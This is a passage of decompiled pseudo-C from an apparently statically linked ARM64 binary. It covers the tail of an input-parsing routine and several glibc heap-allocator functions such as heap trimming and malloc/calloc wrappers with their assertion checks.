  uVar48 = (ulong)local_760 & 0xffffffff;
  uVar60 = uVar17;
  if (iVar19 < 10) {
    if (local_4a0 == local_498) {
      uVar21 = 1;
      local_720 = local_700;
      local_700 = (undefined1 (*) [16])CONCAT44(local_700._4_4_,uVar14);
      local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,iVar16);
      FUN_0041ff80(&local_4a0);
      uVar14 = (uint)local_700;
      pauVar53 = local_720;
      iVar16 = (uint)local_6f0;
    }
    else {
      uVar21 = 1;
      (*local_4a0)[0] = (char)iVar19 + 0x30;
      local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
    }
  }
  else if ((((uint)local_760 ^ 1) & (uint)(iVar19 == 0xb)) == 0) {
    if (((uint)(iVar19 == 10) & (uint)local_740 & ((uint)local_760 ^ 1) & 1) == 0) {
LAB_00428660:
      pauVar41 = local_720;
      pauVar53 = local_700;
      pauVar23 = local_4a0;
      if (uVar14 != 0xffffffff) {
        pauVar59 = (undefined1 (*) [16])((long)pauVar59[-1] + 0xf);
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
        FUN_0042f3ec(pauVar46,uVar14 & 0xff);
        pauVar53 = local_700;
        pauVar23 = local_4a0;
        uVar14 = (uint)local_6f0;
      }
      goto joined_r0x00428764;
    }
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
    pauVar23 = local_6e0;
    local_700 = pauVar46;
    while( true ) {
      bVar37 = (*pauVar23)[0];
      if (bVar37 == 0) break;
      if (local_4a0 == local_498) {
        pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
        FUN_0041ff80(&local_4a0,bVar37);
      }
      else {
        pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
        (*local_4a0)[0] = bVar37;
        local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
      }
    }
    uVar48 = (ulong)bVar37;
    pauVar46 = local_700;
    uVar47 = (uint)local_6f0;
  }
  else {
    local_700 = local_720;
    pauVar23 = local_748;
    local_6f0 = pauVar46;
    while (ppuVar9 = (undefined **)*pauVar23, *(byte *)ppuVar9 != 0) {
      if (local_4a0 == local_498) {
        pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
        FUN_0041ff80(&local_4a0);
      }
      else {
        pauVar23 = (undefined1 (*) [16])((long)*pauVar23 + 1);
        (*local_4a0)[0] = *(byte *)ppuVar9;
        local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
      }
    }
    uVar48 = 1;
    pauVar41 = local_700;
    pauVar46 = local_6f0;
  }
LAB_00428734:
  pauVar23 = local_4a0;
  if (iVar16 == 0) goto joined_r0x00428764;
  uVar17 = uVar60;
  if (uVar14 == 0xffffffff) {
    *(int *)local_6b0[5] = local_6d4;
    goto joined_r0x00428764;
  }
LAB_00428820:
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar54 = (ulong)*pbVar43;
  }
  else {
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,iVar16);
    local_700 = pauVar53;
    uVar29 = FUN_0042e8ac(pauVar46);
    uVar54 = uVar29 & 0xffffffff;
    pauVar53 = local_700;
    iVar16 = (uint)local_6f0;
    if ((int)uVar29 == -1) goto code_r0x0042899c;
  }
  pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
  iVar16 = iVar16 - (uint)(0 < iVar16);
  goto LAB_00428370;
code_r0x0042899c:
  local_6d4 = *(int *)local_6b0[5];
  uVar14 = 0xffffffff;
  pauVar23 = local_4a0;
joined_r0x00428764:
  if (pauVar23 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
LAB_0042258c:
  pauVar27 = (undefined1 (*) [16])((long)pauVar23 - (long)local_490);
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  if (pauVar27 == local_780) goto switchD_0042044c_default;
LAB_004225a8:
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  if (((((uint)local_6c0 >> 0xb & 1) != 0) &&
      ((undefined1 (*) [16])((ulong)(uVar15 + 2) & 0xff) == pauVar27)) || ((uVar21 & 1) == 0))
  goto switchD_0042044c_default;
LAB_004225b8:
  if (pauVar23 == local_498) {
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
    local_700 = pauVar53;
    FUN_0041ff80(&local_4a0,0);
    pauVar53 = local_700;
    uVar14 = (uint)local_6f0;
  }
  else {
    local_4a0 = (undefined1 (*) [16])((long)*pauVar23 + 1);
    (*pauVar23)[0] = 0;
  }
  if (local_4a0 == (undefined1 (*) [16])0x0) goto LAB_004214ac;
  uVar15 = (uint)local_6c0 & 0x80;
  uVar21 = (ulong)local_6c0 & 8;
  uVar48 = (ulong)local_6c0 & 8;
  uVar54 = (ulong)local_6c0 & 8;
  local_6f0 = pauVar53;
  if (((uint)local_6c0 >> 1 & 1) == 0) {
    if (((ulong)local_6c0 & 3) == 0) {
      local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar14);
      uVar18 = FUN_00468280(local_490,&local_688,uVar15);
      uVar47 = (uint)local_6c0;
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if (uVar54 != 0) {
        pauVar53 = local_6f0;
        if (local_688 == local_490) goto switchD_0042044c_default;
        goto LAB_0042191c;
      }
      if (local_688 == local_490) goto switchD_0042044c_default;
      if ((uint)local_6f8 == 0) {
        uVar40 = local_670._8_4_;
        if ((int)local_670._8_4_ < 0) {
          iVar16 = local_670._8_4_ + 8;
          local_670._8_4_ = iVar16;
          if (iVar16 < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar40);
            goto LAB_004258f4;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      else {
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = local_630._8_4_;
        if (iVar16 != 0) {
          bVar13 = false;
          bVar34 = false;
          iVar45 = local_630._8_4_;
          do {
            if (iVar45 < 0) {
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
                bVar34 = true;
                if (iVar16 != 0) goto LAB_00429574;
                goto LAB_00429620;
              }
              bVar34 = true;
            }
            else {
LAB_00429574:
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              if (iVar16 == 0) goto LAB_00429620;
              uVar21 = uVar21 + 8;
              bVar13 = true;
            }
            iVar16 = iVar16 + -1;
          } while (iVar16 != 0);
          if (bVar13) {
LAB_00429620:
            local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
            local_640._0_8_ = uVar21;
          }
          if (bVar34) {
            local_630._12_4_ = (undefined4)((ulong)*(undefined8 *)(local_710[1] + 8) >> 0x20);
            local_630._8_4_ = iVar45;
            local_630._0_8_ = *(undefined8 *)local_710[1];
            iVar19 = iVar45;
          }
        }
        if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
          plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
        }
        else {
          plVar24 = (long *)local_640._0_8_;
          local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
        }
      }
LAB_004258f4:
      *(undefined4 *)*plVar24 = uVar18;
      if (local_490 == local_688) goto switchD_0042044c_default;
      goto LAB_004257f0;
    }
LAB_0042580c:
    local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar14);
    uVar22 = FUN_00465aa0(local_490,&local_688);
    uVar47 = (uint)local_6c0;
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if (uVar48 == 0) {
      if (local_688 == local_490) goto switchD_0042044c_default;
      if ((uint)local_6f8 == 0) {
        uVar18 = local_670._8_4_;
        if ((int)local_670._8_4_ < 0) {
          iVar16 = local_670._8_4_ + 8;
          local_670._8_4_ = iVar16;
          if (iVar16 < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar18);
            goto LAB_0042904c;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      else {
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = local_630._8_4_;
        if (iVar16 != 0) {
          bVar13 = false;
          bVar34 = false;
          iVar45 = local_630._8_4_;
          do {
            if (iVar45 < 0) {
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
                bVar34 = true;
                if (iVar16 != 0) goto LAB_004292a4;
                goto LAB_00429358;
              }
              bVar34 = true;
            }
            else {
LAB_004292a4:
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              if (iVar16 == 0) goto LAB_00429358;
              uVar21 = uVar21 + 8;
              bVar13 = true;
            }
            iVar16 = iVar16 + -1;
          } while (iVar16 != 0);
          if (bVar13) {
LAB_00429358:
            local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
            local_640._0_8_ = uVar21;
          }
          if (bVar34) {
            local_630._12_4_ = (undefined4)((ulong)*(undefined8 *)(local_710[1] + 8) >> 0x20);
            local_630._8_4_ = iVar45;
            local_630._0_8_ = *(undefined8 *)local_710[1];
            iVar19 = iVar45;
          }
        }
        if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
          plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
        }
        else {
          plVar24 = (long *)local_640._0_8_;
          local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
        }
      }
LAB_0042904c:
      *(undefined8 *)*plVar24 = uVar22;
      if (local_688 == local_490) goto switchD_0042044c_default;
      goto LAB_004257f0;
    }
    pauVar53 = local_6f0;
    if (local_688 == local_490) goto switchD_0042044c_default;
  }
  else {
    if ((local_758 & 1) != 0) goto LAB_0042580c;
    local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar14);
    FUN_0046aa40(local_490,&local_688);
    uVar47 = (uint)local_6c0;
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if (uVar21 == 0) {
      if (local_688 == local_490) goto switchD_0042044c_default;
      if ((uint)local_6f8 != 0) {
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = local_630._8_4_;
        if (iVar16 != 0) {
          bVar13 = false;
          iVar45 = local_630._8_4_;
          do {
            if (-1 < iVar45) goto LAB_00428eec;
            iVar45 = iVar45 + 8;
            if (0 < iVar45) {
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              bVar13 = true;
              goto joined_r0x00428ee8;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
          goto LAB_00428f10;
        }
        goto LAB_00428f20;
      }
      uVar18 = local_670._8_4_;
      if ((int)local_670._8_4_ < 0) {
        iVar16 = local_670._8_4_ + 8;
        local_670._8_4_ = iVar16;
        if (iVar16 < 1) {
          plVar24 = (long *)(lStack_678 + (int)uVar18);
          goto LAB_004257e0;
        }
      }
      plVar24 = local_680;
      local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      goto LAB_004257e0;
    }
    pauVar53 = local_6f0;
    if (local_688 == local_490) goto switchD_0042044c_default;
  }
  goto LAB_0042191c;
joined_r0x00428ee8:
  if (iVar16 == 0) goto LAB_00428f7c;
LAB_00428eec:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00428f7c;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00428ee8;
LAB_00428f7c:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar21;
LAB_00428f10:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_00428f20:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_004257e0:
  puVar31 = (undefined8 *)*plVar24;
  puVar31[1] = extraout_var_00;
  *puVar31 = CONCAT44(extraout_var,extraout_s0);
  if (local_490 == local_688) goto switchD_0042044c_default;
LAB_004257f0:
  uVar15 = 0;
  local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
  pauVar53 = local_6f0;
  goto LAB_00420220;
LAB_004209c8:
  goto joined_r0x0042051c;
code_r0x00420228:
  if (uVar15 != 0) {
    if (uVar47 == 0xffffffff) {
      puVar36 = *(undefined **)((long)pauVar53[6] + 8);
      iVar16 = local_6d4;
LAB_0042579c:
      do {
        uVar2 = *(ushort *)(puVar36 + -2);
        *(int *)pauVar56[5] = iVar16;
      } while ((uVar2 >> 0xd & 1) != 0);
    }
    else {
      pbVar43 = *(byte **)pauVar46[1];
      do {
        while (pbVar20 = *(undefined **)((long)*pauVar46 + 8), pbVar43 <= pbVar20) {
          uVar21 = FUN_0042e8ac(pauVar46);
          if ((int)uVar21 == -1) {
            puVar36 = *(undefined **)((long)pauVar53[6] + 8);
            if ((*(ushort *)(puVar36 + -2) >> 0xd & 1) == 0) goto switchD_0042044c_default;
            iVar16 = *(int *)pauVar56[5];
            goto LAB_0042579c;
          }
          if ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar21 * 2) >> 0xd &
              1) == 0) goto LAB_00423700;
          pbVar43 = *(byte **)pauVar46[1];
        }
        puVar36 = *(undefined **)((long)pauVar53[6] + 8);
        *(byte **)((long)*pauVar46 + 8) = pbVar20 + 1;
        uVar21 = (ulong)*pbVar20;
      } while ((*(ushort *)(puVar36 + uVar21 * 2) >> 0xd & 1) != 0);
LAB_00423700:
      local_698 = pauVar46;
      FUN_0042f3ec(pauVar46,(uint)uVar21 & 0xff);
      pauVar46 = local_698;
    }
  }
switchD_0042044c_default:
  if ((*(uint *)*pauVar46 >> 0xf & 1) == 0) {
    puVar36 = *(undefined **)((long)pauVar46[8] + 8);
    iVar16 = *(int *)(puVar36 + 4);
    if (*PTR_DAT_0051fb58 == '\0') {
      if (iVar16 != 0) goto LAB_00420e30;
      *(undefined8 *)(puVar36 + 8) = 0;
      puVar36 = *(undefined **)((long)pauVar46[8] + 8);
      iVar16 = FUN_004b09a0(0,puVar36);
      if (1 < iVar16) {
        FUN_00431204(puVar36);
      }
    }
    else if (iVar16 == 0) {
      *(undefined8 *)(puVar36 + 8) = 0;
      **(undefined4 **)((long)pauVar46[8] + 8) = 0;
    }
    else {
LAB_00420e30:
      *(int *)(puVar36 + 4) = iVar16 + -1;
    }
  }
  FUN_00431028(pauVar57);
  if (local_490 != pauVar58) {
    FUN_0043a32c();
  }
  pauVar53 = local_6d0;
  puVar10 = local_718;
  if ((int)local_6a8 == -1) {
    for (; puVar10 != (ulong *)0x0; puVar10 = (ulong *)puVar10[1]) {
      uVar21 = 0;
      if (*puVar10 != 0) {
        do {
          FUN_0043a32c(*(undefined8 *)puVar10[uVar21 + 2]);
          lVar51 = uVar21 + 2;
          uVar21 = uVar21 + 1;
          *(undefined8 *)puVar10[lVar51] = 0;
        } while (uVar21 < *puVar10);
      }
    }
LAB_0042052c:
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
  }
  else if (local_6d0 != (undefined1 (*) [16])0x0) {
    FUN_0043a32c(*(long *)local_6d0);
    *(long *)pauVar53 = 0;
  }
  if (local_68 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
  }
  return (ulong)local_6a8 & 0xffffffff;
}

// ---- FUN_0042bc20 @ 0042bc20 ----

int FUN_0042bc20(undefined8 param_1,undefined8 param_2,long param_3)

{
  long lVar1;
  
  if (param_3 == 0) {
    return 0;
  }
  lVar1 = FUN_0042b3c0();
  return -(uint)(param_3 != lVar1);
}

// ---- FUN_00430c2c @ 00430c2c ----

ulong FUN_00430c2c(uint *param_1)

{
  ulong uVar1;
  byte *pbVar2;
  byte *pbVar3;
  
  pbVar2 = *(byte **)(param_1 + 10);
  pbVar3 = *(byte **)(param_1 + 4);
  if (*(byte **)(param_1 + 4) < pbVar2) {
    *(byte **)(param_1 + 4) = pbVar2;
    pbVar3 = pbVar2;
  }
  if ((*param_1 & 0xc00) == 0xc00) {
    *param_1 = *param_1 & 0xfffff7ff;
    *(byte **)(param_1 + 2) = pbVar2;
    *(undefined8 *)(param_1 + 10) = *(undefined8 *)(param_1 + 0xc);
  }
  else {
    pbVar2 = *(byte **)(param_1 + 2);
  }
  if (pbVar2 < pbVar3) {
    uVar1 = (ulong)*pbVar2;
  }
  else {
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00436c70 @ 00436c70 ----

void FUN_00436c70(undefined4 *param_1,ulong param_2)

{
  long lVar1;
  ulong uVar2;
  ulong uVar3;
  long lVar4;
  ulong uVar5;
  long lVar6;
  long lVar7;
  uint uVar8;
  undefined8 *puVar9;
  undefined8 *puVar10;
  undefined8 *puVar11;
  undefined8 *puVar12;
  char local_69;
  long local_68;
  
  uVar2 = DAT_00520988;
  local_68 = *(long *)PTR_DAT_0051fb38;
  if (0xffff < param_2) {
    if (param_1 == &DAT_00520a20) {
      puVar9 = &DAT_00520980;
      if (DAT_00520980 <= (*(ulong *)(DAT_00520a28 + 8) & 0xfffffffffffffff8)) {
        if (local_68 == *(long *)PTR_DAT_0051fb38) {
          FUN_00436b40(DAT_00520988,0,&DAT_00520980,0);
          return;
        }
        goto LAB_004370a8;
      }
    }
    else {
      puVar11 = *(undefined8 **)(param_1 + 2);
      puVar9 = (undefined8 *)((ulong)puVar11 & 0xfffffffffc000000);
      if ((undefined4 *)*puVar9 != param_1) {
        FUN_00460a80("heap->ar_ptr == av","malloc.c",0x11c2,"_int_free_maybe_trim");
      }
      if (puVar11 == puVar9 + 6) {
        lVar6 = DAT_00520988 + 0x20;
        puVar10 = puVar9;
        puVar12 = puVar11;
        do {
          puVar9 = (undefined8 *)puVar10[1];
          lVar4 = puVar9[2] + -0x10;
          uVar5 = (long)puVar9 + lVar4 & 0xf;
          lVar4 = lVar4 - uVar5;
          if (*(long *)((long)puVar9 + lVar4 + 8) != 1) {
            FUN_00460a80("chunksize_nomask (p) == (0 | PREV_INUSE)","arena.c",0x228,"heap_trim");
          }
          lVar7 = -*(long *)((long)puVar9 + lVar4);
          puVar11 = (undefined8 *)((long)puVar9 + (lVar4 - *(long *)((long)puVar9 + lVar4)));
          lVar1 = (puVar11[1] & 0xfffffffffffffff8) + uVar5;
          if (0x3e < lVar1 + 0xfU) {
            FUN_00460a80("new_size > 0 && new_size < (long) (2 * MINSIZE)","arena.c",0x22b,
                         "heap_trim");
          }
          uVar5 = lVar1 + 0x10;
          if (((puVar11[1] & 1) == 0) &&
             (uVar5 = uVar5 + *(long *)((long)puVar9 + lVar7 + lVar4), 0x3fffffe < uVar5 - 1)) {
            FUN_00460a80("new_size > 0 && new_size < max_size","arena.c",0x22e,"heap_trim");
          }
          if ((0x4000000 - puVar9[2]) + uVar5 < (ulong)(lVar6 + puVar10[4])) {
            uVar5 = puVar12[1];
            puVar9 = puVar10;
            puVar11 = puVar12;
            break;
          }
          *(long *)(param_1 + 0x20c) = *(long *)(param_1 + 0x20c) - puVar10[2];
          if (DAT_00533a98 == puVar10 + 0x800000) {
            DAT_00533a98 = (undefined8 *)0x0;
          }
          FUN_00444ec0(puVar10,0x4000000);
          if ((puVar11[1] & 1) == 0) {
            puVar11 = (undefined8 *)((long)puVar11 - *(long *)((long)puVar9 + lVar7 + lVar4));
            FUN_00435ed0(puVar11);
          }
          if (((long)puVar11 + uVar5 & puVar9[4] - 1) != 0) {
            FUN_00460a80("((unsigned long) ((char *) p + new_size) & (heap->pagesize - 1)) == 0",
                         "arena.c",0x23d,"heap_trim");
          }
          if ((long)puVar11 + uVar5 != (long)puVar9 + puVar9[2]) {
            FUN_00460a80("((char *) p + new_size) == ((char *) heap + heap->size)","arena.c",0x23f,
                         "heap_trim");
          }
          *(undefined8 **)(param_1 + 2) = puVar11;
          uVar5 = uVar5 | 1;
          puVar11[1] = uVar5;
          puVar10 = puVar9;
          puVar12 = puVar11;
        } while (puVar11 == puVar9 + 6);
      }
      else {
        uVar5 = puVar11[1];
      }
      uVar5 = uVar5 & 0xfffffffffffffff8;
      if ((((DAT_00520980 <= uVar5) && (uVar3 = uVar5 - 0x21, -1 < (long)uVar3 && uVar2 < uVar3)) &&
          (uVar2 = -puVar9[4] & uVar3 - uVar2, uVar2 != 0)) &&
         (lVar6 = puVar9[2] - uVar2, 0x2f < lVar6)) {
        if ((int)DAT_00520a18 < 0) {
          uVar8 = *(uint *)PTR_DAT_0051fc88;
          DAT_00520a18 = uVar8;
          if (uVar8 == 0) {
            uVar3 = FUN_004440e0("/proc/sys/vm/overcommit_memory",0x80000);
            if (-1 < (int)uVar3) {
              lVar4 = FUN_004442c0(uVar3,&local_69,1);
              if (0 < lVar4) {
                uVar8 = (uint)(local_69 == '2');
              }
              DAT_00520a18 = uVar8;
              FUN_00443e60(uVar3 & 0xffffffff);
            }
            if (DAT_00520a18 == 0) goto LAB_00436f14;
          }
LAB_00436fa4:
          lVar4 = FUN_00444de0((long)puVar9 + lVar6,uVar2,0,0x32,0xffffffff,0);
          if (lVar4 == -1) goto LAB_00436e24;
          puVar9[3] = lVar6;
        }
        else {
          if (DAT_00520a18 != 0) goto LAB_00436fa4;
LAB_00436f14:
          FUN_00444d80((long)puVar9 + lVar6,uVar2,4);
        }
        puVar9[2] = lVar6;
        *(ulong *)(param_1 + 0x20c) = *(long *)(param_1 + 0x20c) - uVar2;
        puVar11[1] = uVar5 - uVar2 | 1;
      }
    }
  }
LAB_00436e24:
  puVar9 = (undefined8 *)(local_68 - *(long *)PTR_DAT_0051fb38);
  if (puVar9 == (undefined8 *)0x0) {
    return;
  }
LAB_004370a8:
  FUN_00446880(PTR_DAT_0051fb38,0,puVar9);
}

// ---- FUN_00438808 @ 00438808 ----

long FUN_00438808(undefined8 param_1)

{
  int iVar1;
  uint uVar2;
  long lVar3;
  undefined4 *puVar4;
  ulong uVar5;
  undefined4 *puVar6;
  
  if (*PTR_DAT_0051fb58 == '\0') {
    lVar3 = tpidr_el0;
    puVar6 = *(undefined4 **)(lVar3 + 0x58);
    if (puVar6 == (undefined4 *)0x0) {
      puVar6 = (undefined4 *)FUN_004363c4(param_1,0);
      lVar3 = FUN_00437cc0(puVar6,param_1);
      if (lVar3 == 0 && puVar6 != (undefined4 *)0x0) goto LAB_00438900;
LAB_0043891c:
      if (puVar6 != (undefined4 *)0x0) goto LAB_00438868;
    }
    else {
      iVar1 = FUN_004b0730(0,1,puVar6);
      if (iVar1 != 0) {
        FUN_00431100(puVar6);
      }
      lVar3 = FUN_00437cc0(puVar6,param_1);
      if (lVar3 == 0) {
LAB_00438900:
        puVar6 = (undefined4 *)FUN_004368e0(puVar6,param_1);
        lVar3 = FUN_00437cc0(puVar6,param_1);
        goto LAB_0043891c;
      }
LAB_00438868:
      iVar1 = FUN_004b09a0(0,puVar6);
      if (1 < iVar1) {
        FUN_00431204(puVar6);
      }
    }
    if ((DAT_00533ad1 & 1) == 0) {
      uVar5 = lVar3 - 0x10;
      if (lVar3 == 0) goto LAB_00438a1c;
LAB_004388a0:
      uVar2 = (uint)*(undefined8 *)(uVar5 + 8);
    }
    else {
      if ((lVar3 == 0) ||
         (lVar3 = FUN_00445b40(lVar3,(*(ulong *)(lVar3 + -8) & 0xfffffffffffffff8) - 0x10),
         lVar3 == 0)) goto LAB_00438a1c;
      uVar5 = lVar3 - 0x10;
      if ((DAT_00533ad1 & 1) == 0) goto LAB_004388a0;
      uVar2 = (uint)*(undefined8 *)(lVar3 + -8);
    }
    if ((uVar2 >> 1 & 1) == 0) {
      if (((uint)*(undefined8 *)(uVar5 + 8) >> 2 & 1) == 0) {
        puVar4 = &DAT_00520a20;
      }
      else {
        puVar4 = *(undefined4 **)(uVar5 & 0xfffffffffc000000);
      }
      if (puVar6 != puVar4) {
        FUN_00460a80("!victim || chunk_is_mmapped (mem2chunk (victim)) || ar_ptr == arena_for_chunk (mem2chunk (victim))"
                     ,"malloc.c",0xccc,"__libc_malloc2");
      }
    }
  }
  else {
    lVar3 = FUN_00437cc0(&DAT_00520a20,param_1);
    if ((DAT_00533ad1 & 1) == 0) {
LAB_00438948:
      if (lVar3 != 0) {
        if ((DAT_00533ad1 & 1) == 0) {
          uVar2 = (uint)*(undefined8 *)(lVar3 + -8);
        }
        else {
          uVar2 = (uint)*(undefined8 *)(lVar3 + -8);
        }
        if ((uVar2 >> 1 & 1) != 0) {
          return lVar3;
        }
        if (((uint)*(undefined8 *)(lVar3 + -8) >> 2 & 1) == 0) {
          return lVar3;
        }
        if (*(undefined4 **)(lVar3 - 0x10U & 0xfffffffffc000000) == &DAT_00520a20) {
          return lVar3;
        }
        FUN_00460a80("!victim || chunk_is_mmapped (mem2chunk (victim)) || &main_arena == arena_for_chunk (mem2chunk (victim))"
                     ,"malloc.c",0xcb6,"__libc_malloc2");
      }
    }
    else if (lVar3 != 0) {
      lVar3 = FUN_00445b40(lVar3,(*(ulong *)(lVar3 + -8) & 0xfffffffffffffff8) - 0x10);
      goto LAB_00438948;
    }
LAB_00438a1c:
    lVar3 = 0;
  }
  return lVar3;
}

// ---- FUN_00439180 @ 00439180 ----

undefined8 * FUN_00439180(ulong param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined8 *puVar3;
  long lVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  undefined8 *puVar7;
  ulong uVar8;
  ulong uVar9;
  undefined8 *puVar10;
  
  puVar1 = PTR_DAT_0051fb58;
  if (*PTR_DAT_0051fb58 == '\0') {
    lVar4 = tpidr_el0;
    puVar7 = *(undefined8 **)(lVar4 + 0x58);
    if (puVar7 == (undefined8 *)0x0) {
      uVar9 = 0;
      puVar6 = (undefined8 *)FUN_004363c4(param_1,0);
      puVar10 = puVar6;
      if (puVar6 == (undefined8 *)0x0) goto LAB_004391c0;
    }
    else {
      iVar2 = FUN_004b0730(0,1,puVar7);
      puVar6 = puVar7;
      if (iVar2 != 0) {
        FUN_00431100(puVar7);
      }
    }
    puVar10 = (undefined8 *)puVar6[1];
    uVar9 = puVar10[1] & 0xfffffffffffffff8;
    puVar7 = puVar6;
    if (puVar6 == (undefined8 *)&DAT_00520a20) goto LAB_004391c0;
    uVar8 = (((ulong)puVar10 & 0xfffffffffc000000) +
            *(long *)(((ulong)puVar10 & 0xfffffffffc000000) + 0x18)) - (long)puVar10;
    if (uVar9 < uVar8) {
      uVar9 = uVar8;
    }
    puVar3 = (undefined8 *)FUN_00437cc0(puVar6,param_1);
    if (puVar3 != (undefined8 *)0x0) goto LAB_004391d4;
LAB_004392ec:
    if (*puVar1 != '\0') {
      return puVar3;
    }
    if (puVar6 == (undefined8 *)0x0) {
      return puVar3;
    }
    lVar4 = FUN_004368e0(puVar6,param_1);
    puVar5 = (undefined8 *)FUN_00437cc0(lVar4,param_1);
    if ((lVar4 != 0) && (iVar2 = FUN_004b09a0(0,lVar4), 1 < iVar2)) {
      FUN_00431204(lVar4);
    }
    if (puVar5 == (undefined8 *)0x0) {
      return puVar3;
    }
LAB_00439328:
    puVar7 = puVar5 + -2;
    puVar3 = puVar5;
joined_r0x00439248:
    if ((DAT_00533ad1 & 1) != 0) {
      puVar7 = (undefined8 *)FUN_00445a80(puVar3,(puVar7[1] & 0xfffffffffffffff8) - 0x10);
      return puVar7;
    }
  }
  else {
    uVar9 = DAT_00520a28[1] & 0xfffffffffffffff8;
    puVar7 = (undefined8 *)&DAT_00520a20;
    puVar10 = DAT_00520a28;
LAB_004391c0:
    puVar3 = (undefined8 *)FUN_00437cc0(puVar7,param_1);
    puVar6 = puVar7;
    if (puVar3 == (undefined8 *)0x0) goto LAB_004392ec;
LAB_004391d4:
    puVar7 = puVar3 + -2;
    puVar5 = puVar3;
    if ((DAT_00533ad1 & 1) != 0) {
      if (((uint)puVar3[-1] >> 1 & 1) == 0) goto LAB_004391f4;
LAB_004393ec:
      if (*puVar1 == '\0') {
joined_r0x004393f4:
        if (puVar6 != (undefined8 *)0x0) {
          iVar2 = FUN_004b09a0(0,puVar6);
          if (1 < iVar2) goto LAB_004394b8;
          goto LAB_00439328;
        }
      }
      goto joined_r0x00439248;
    }
    if (((uint)puVar3[-1] >> 1 & 1) == 0) {
LAB_004391f4:
      if (((uint)puVar3[-1] >> 2 & 1) != 0) {
        if (*(undefined8 **)((ulong)puVar7 & 0xfffffffffc000000) != puVar6) goto LAB_004394dc;
        goto LAB_004393ec;
      }
      if (puVar6 != (undefined8 *)&DAT_00520a20) {
LAB_004394dc:
        FUN_00460a80("!mem || chunk_is_mmapped (mem2chunk (mem)) || av == arena_for_chunk (mem2chunk (mem))"
                     ,"malloc.c",0xe66,"__libc_calloc2");
      }
      if ((*puVar1 != '\0') || (iVar2 = FUN_004b09a0(0,&DAT_00520a20), iVar2 < 2))
      goto joined_r0x00439248;
LAB_004394b8:
